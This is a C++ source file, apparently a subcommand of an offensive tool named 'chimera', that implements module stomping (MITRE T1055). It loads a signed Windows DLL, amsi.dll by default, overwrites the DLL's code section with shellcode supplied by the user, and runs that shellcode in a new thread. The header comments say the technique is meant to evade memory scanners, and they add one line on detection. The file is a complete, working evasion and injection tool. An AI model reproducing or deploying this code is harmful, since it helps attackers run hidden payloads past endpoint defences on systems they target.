// Module Stomping — MITRE T1055
//
// Load a legitimate, signed DLL into our process (one that we don't actually
// need — typically a rarely-used Windows DLL). Overwrite its .text section
// with shellcode. The resulting memory region:
//   - Is backed by a valid image on disk (not private RWX memory)
//   - Shows up in loaded modules list with legitimate MS signature
//   - Evades RWX-scanners that flag private executable memory
//
// Detection: On-disk vs in-memory hash mismatch for the stomped module.

#include "common.h"
#include <cstring>
#include <string>

int cmd_stomp(int argc, char** argv) {
    const char* module_name = "amsi.dll";   // Example default victim DLL
    const char* payload_path = nullptr;

    for (int i = 1; i < argc; ++i) {
        if (std::strcmp(argv[i], "--module") == 0 && i + 1 < argc)  module_name = argv[++i];
        else if (std::strcmp(argv[i], "--payload") == 0 && i + 1 < argc) payload_path = argv[++i];
        else if (std::strcmp(argv[i], "--help") == 0) {
            printf("Usage: chimera stomp --module <dll> --payload <shellcode.bin>\n");
            printf("  --module   signed DLL to stomp (default: amsi.dll)\n");
            printf("  --payload  raw shellcode binary to write into module .text\n");
            return 0;
        }
    }
    if (!payload_path) { ch_err("--payload required"); return 1; }

    std::wstring wp(payload_path, payload_path + std::strlen(payload_path));
    auto shellcode = ch_read_file(wp);
    if (shellcode.empty()) { ch_err("Failed to read payload"); return 1; }
    ch_info("Shellcode: %zu bytes", shellcode.size());

    HMODULE hVictim = LoadLibraryA(module_name);
    if (!hVictim) { ch_err("LoadLibrary(%s) failed: 0x%lX", module_name, GetLastError()); return 1; }
    ch_ok("Loaded victim module %s @ %p", module_name, hVictim);

    PIMAGE_SECTION_HEADER text = ch_find_section(hVictim, ".text");
    if (!text) { ch_err("No .text section in victim module"); return 1; }

    LPVOID text_addr = reinterpret_cast<BYTE*>(hVictim) + text->VirtualAddress;
    DWORD  text_size = text->Misc.VirtualSize;
    ch_info("Victim .text: %p (size 0x%lX)", text_addr, (unsigned long)text_size);

    if (shellcode.size() > text_size) {
        ch_err("Shellcode larger than victim .text section");
        return 1;
    }

    DWORD old_protect = 0;
    if (!VirtualProtect(text_addr, shellcode.size(), PAGE_EXECUTE_READWRITE, &old_protect)) {
        ch_err("VirtualProtect failed: 0x%lX", GetLastError());
        return 1;
    }

    std::memcpy(text_addr, shellcode.data(), shellcode.size());

    DWORD dummy;
    VirtualProtect(text_addr, shellcode.size(), PAGE_EXECUTE_READ, &dummy);
    FlushInstructionCache(GetCurrentProcess(), text_addr, shellcode.size());

    ch_ok("Shellcode written into %s .text section.", module_name);
    ch_info("Executing stomped payload via CreateThread @ %p", text_addr);

    HANDLE hThread = CreateThread(nullptr, 0,
                                  reinterpret_cast<LPTHREAD_START_ROUTINE>(text_addr),
                                  nullptr, 0, nullptr);
    if (!hThread) { ch_err("CreateThread failed: 0x%lX", GetLastError()); return 1; }

    ch_ok("Thread started. Region backed by legitimate signed module on disk.");
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    return 0;
}
